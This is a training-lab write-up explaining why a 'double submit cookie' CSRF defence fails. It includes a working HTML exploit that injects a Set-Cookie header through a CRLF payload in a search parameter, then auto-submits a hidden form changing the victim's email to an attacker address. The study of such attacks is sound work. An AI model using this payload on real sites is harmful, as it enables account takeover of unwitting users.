# Lab 6 — CSRF: CSRF where token is duplicated in cookie

**Level:** Practitioner | **Status:** Solved

The classic insecure **"double submit cookie"** CSRF prevention pattern. The server does **zero server-side token tracking**: confirmed via Burp Repeater that it just checks the submitted `csrf` body parameter is textually identical to a separate `csrf` cookie's value, with no database/session lookup involved.

## Why that's broken

Since the attacker fully controls both sides of the comparison, no real/stolen token is needed at all — any arbitrary shared value (e.g. `fake`) works, as long as it ends up in both places on the victim's browser at request time.

## Exploit

Reused the exact same header-injection delivery mechanism discovered in [Lab 5](./lab-05.md):

```html
<img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
<form action="https://TARGET/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="hacker@attacker-website.com" />
  <input type="hidden" name="csrf" value="fake" />
</form>
```

Plant `csrf=fake` via the image's failed load, then submit a hidden form whose `csrf` field is also hardcoded to `fake`.

## Lesson

The "double submit cookie" defense is fundamentally insecure on its own — no cryptographic binding, no server-side record. It only works as real protection when the cookie is tied to something the attacker can't control or predict (bound to the real session, or `HttpOnly` *and* zero cookie-injection vectors anywhere on the origin). Here, "attacker controls both compared values" plus "a reflected header-injection bug lets the attacker plant their chosen cookie on the victim" makes the defense worthless.

---

[← Lab 5](./lab-05.md) · [All CSRF labs](./README.md) · [Lab 7 →](./lab-07.md)
